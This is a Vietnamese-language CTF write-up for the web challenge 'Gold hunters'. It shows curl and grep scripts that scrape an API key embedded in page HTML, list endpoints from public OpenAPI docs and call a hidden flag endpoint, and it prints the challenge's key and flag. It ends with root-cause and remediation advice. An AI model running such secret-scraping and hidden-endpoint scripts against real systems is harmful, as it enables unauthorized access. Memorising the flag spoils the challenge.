# Gold hunters — CTF Writeup

> Category: Web  
> Difficulty: 304 points  
> Challenge author: The DT  
> Flag: `LYKNCTF{777ad080545e4117b7ccc099f69b17bc}`

## 1. Tóm tắt ngắn gọn

Bài **Gold hunters** là một thử thách Web có hướng khai thác chính là **lộ thông tin phía client** và **lộ tài liệu API backend**.

Trang web chỉ hiển thị một form liên hệ đơn giản. Nhưng khi xem source HTML, ta thấy ứng dụng nhúng trực tiếp `window.API_KEY` vào trang. Sau đó, khi thử các endpoint API, route `/api/contact` trả về lỗi `Invalid or missing API key`, chứng minh backend đang dùng API key này để xác thực.

Điểm mấu chốt là tài liệu Swagger/OpenAPI vẫn được public tại `/api/docs` và `/api/openapi.json`. Trong OpenAPI schema có endpoint ẩn `/api/get-flag`. Gọi endpoint này với header `X-API-Key` lấy được flag.

Luồng khai thác:

```text
View Source → lộ window.API_KEY
/api/contact → xác nhận cần X-API-Key
/api/docs → Swagger UI public
/api/openapi.json → lộ /api/get-flag
GET /api/get-flag + X-API-Key → flag
```

## 2. Recon ban đầu

Từ CTFd, mô tả challenge có câu:

```text
It looks like they intentionally or unintentionally put some gold in front of your eye. Can you find it?
```

Cụm “in front of your eye” gợi ý rằng dữ liệu quan trọng có thể đang nằm ngay trên giao diện, trong HTML, JavaScript hoặc DevTools.

Instance:

```text
http://53d5563f-259f-497c-b833-9dd343137380.51.79.140.18.nip.io:8080
```

Khi mở trang, ứng dụng chỉ là một form:

```text
Contact us
Send us a message.
Name / Email / Message
```

## 3. Phát hiện API key trong source HTML

Dùng `view-source:` hoặc `curl`, ta thấy đoạn HTML sau:

```html
<script>
  window.API_KEY = "i6iONAQgiK2FH5dGY13La2PwDUFnk2ZtoasM0YwJqH0";
</script>
<script type="module" crossorigin src="/assets/index-B-T8Q2XM.js"></script>
```

Đây là lỗi bảo mật rất rõ: **API key không nên nhúng vào HTML/JavaScript client**. Bất kỳ ai mở DevTools hoặc View Source đều có thể lấy key.

Lệnh lấy key tự động:

```bash
BASE="http://53d5563f-259f-497c-b833-9dd343137380.51.79.140.18.nip.io:8080"
KEY=$(curl -s "$BASE/" | grep -oP 'window\.API_KEY = "\K[^"]+')
echo "$KEY"
```

## 4. Phân tích JavaScript frontend

File frontend chính:

```text
/assets/index-B-T8Q2XM.js
```

Trong bundle, frontend chủ yếu chỉ làm nhiệm vụ gửi form tới endpoint:

```javascript
fetch("/api/contact", {
  method: "POST",
  headers: {"Content-Type":"application/json"},
  body: JSON.stringify(n)
})
```

Form gồm 3 field:

```json
{
  "name": "...",
  "email": "...",
  "message": "..."
}
```

Ban đầu ta có thể nghĩ rằng API key cần được gửi vào `/api/contact` để tạo message, nhưng khi test thì `POST /api/contact` chỉ tạo record mới, chưa ra flag.

## 5. Xác nhận `/api/contact` có xác thực bằng API key

Khi gọi `GET /api/contact` mà không có key:

```bash
curl -i "$BASE/api/contact"
```

Response:

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json

{"detail":"Invalid or missing API key"}
```

Khi thêm header `X-API-Key`:

```bash
curl -i "$BASE/api/contact"   -H "X-API-Key: $KEY"
```

Response trả về danh sách contact:

```json
[
  {
    "id": 5,
    "name": "gold",
    "email": "gold@test.com",
    "message": "...",
    "created_at": "2026-07-06T15:27:14.402158+00:00"
  }
]
```

Tại đây ta biết key là hợp lệ, nhưng endpoint `/api/contact` chỉ đọc dữ liệu contact, chưa phải endpoint flag.

## 6. Tìm tài liệu API bị public

Một bước quan trọng trong pentest API là kiểm tra tài liệu tự động như Swagger/OpenAPI:

```bash
for p in /api/docs /api/redoc /api/openapi.json; do
  echo "===== $p ====="
  curl -s -i "$BASE$p" -H "X-API-Key: $KEY" | head -50
done
```

Kết quả:

```text
/api/docs          -> 200 OK, Swagger UI
/api/redoc         -> 200 OK, ReDoc
/api/openapi.json  -> 200 OK, JSON schema
```

Trong `/api/openapi.json`, ta thấy route ẩn:

```json
"/api/get-flag": {
  "get": {
    "summary": "Get Flag",
    "description": "Well done! You found the hidden flag endpoint.",
    "parameters": [
      {
        "name": "x-api-key",
        "in": "header",
        "required": false
      }
    ]
  }
}
```

Đây là bước quyết định. Endpoint không xuất hiện trong giao diện frontend, nhưng vẫn bị lộ qua OpenAPI.

## 7. Khai thác lấy flag

Payload cuối:

```bash
KEY=$(curl -s "$BASE/" | grep -oP 'window\.API_KEY = "\K[^"]+')

curl -s "$BASE/api/get-flag"   -H "X-API-Key: $KEY" | jq .
```

Response:

```json
{
  "flag": "LYKNCTF{777ad080545e4117b7ccc099f69b17bc}"
}
```

Flag:

```text
LYKNCTF{777ad080545e4117b7ccc099f69b17bc}
```

## 8. Root cause — lỗi nằm ở đâu?

Bài này có 3 lỗi chính:

### 8.1. Client-side secret disclosure

API key được đặt trong HTML:

```javascript
window.API_KEY = "...";
```

Đây là lỗi vì client-side code luôn có thể bị người dùng đọc. Không nên coi JavaScript/HTML là nơi an toàn để lưu secret.

### 8.2. Swagger/OpenAPI public

Các endpoint tài liệu API bị mở public:

```text
/api/docs
/api/redoc
/api/openapi.json
```

Trong môi trường production, API docs nên bị tắt hoặc chỉ cho admin/internal network truy cập.

### 8.3. Security by obscurity

Endpoint `/api/get-flag` bị “ẩn” khỏi frontend, nhưng backend vẫn expose endpoint đó. Việc không hiển thị link trên UI không có nghĩa là endpoint an toàn.

## 9. Bài học pentest rút ra

Khi gặp một web app đơn giản, đừng chỉ test SQLi/XSS ngay. Hãy đi theo thứ tự:

```text
1. Xem source HTML.
2. Xem file JS bundle.
3. Kiểm tra Network tab.
4. Dò các route API.
5. Tìm Swagger/OpenAPI docs.
6. Kiểm tra secret/token/API key có bị lộ ở client không.
7. Dùng key/token đó gọi các endpoint backend.
```

Trong bài này, hướng đúng không phải injection mà là **đọc thông tin bị lộ**.

## 10. Cách phòng tránh trong thực tế

Nếu đây là một hệ thống thật, nên sửa như sau:

- Không nhúng API key/server secret vào HTML hoặc JavaScript.
- Tắt `/api/docs`, `/api/redoc`, `/api/openapi.json` ở production hoặc đặt xác thực mạnh.
- Không đưa endpoint nhạy cảm vào OpenAPI public schema.
- Route nhạy cảm phải kiểm tra quyền thực sự, không chỉ dựa vào một API key lộ phía client.
- Phân biệt rõ public API key và private server secret.
- Log và giám sát các request tới endpoint nhạy cảm.

## 11. Hình ảnh minh chứng

![Màn hình challenge Gold hunters trên CTFd, mô tả “Right in front of your eyes”.](assets/01_challenge_modal.png)

*Màn hình challenge Gold hunters trên CTFd, mô tả “Right in front of your eyes”. Kích thước: 1212x937.*

![Trang web instance hiển thị Contact Form.](assets/02_contact_form.png)

*Trang web instance hiển thị Contact Form. Kích thước: 1870x972.*

![View-source của trang web, lộ biến window.API_KEY trong HTML.](assets/03_view_source_api_key.png)

*View-source của trang web, lộ biến window.API_KEY trong HTML. Kích thước: 1337x690.*

![Thử gửi request bằng DevTools Console và kiểm tra /api/contact.](assets/04_console_api_tests.png)

*Thử gửi request bằng DevTools Console và kiểm tra /api/contact. Kích thước: 1272x902.*

![Terminal lấy flag thành công từ /api/get-flag.](assets/05_flag_success_terminal.png)

*Terminal lấy flag thành công từ /api/get-flag. Kích thước: 901x437.*

![Ảnh xác nhận lấy flag thành công, cùng nội dung với screenshot trước.](assets/06_flag_success_terminal_duplicate.png)

*Ảnh xác nhận lấy flag thành công, cùng nội dung với screenshot trước. Kích thước: 901x437.*


## 12. Script tái hiện nhanh

File `commands/solve.sh` trong gói zip có thể dùng để tái hiện luồng khai thác:

```bash
bash commands/solve.sh
```

Nội dung chính:

```bash
BASE="http://53d5563f-259f-497c-b833-9dd343137380.51.79.140.18.nip.io:8080"
KEY=$(curl -s "$BASE/" | grep -oP 'window\.API_KEY = "\K[^"]+')

curl -s "$BASE/api/openapi.json" -H "X-API-Key: $KEY" | jq '.paths | keys'
curl -s "$BASE/api/get-flag" -H "X-API-Key: $KEY" | jq .
```

---

## Final flag

```text
LYKNCTF{777ad080545e4117b7ccc099f69b17bc}
```
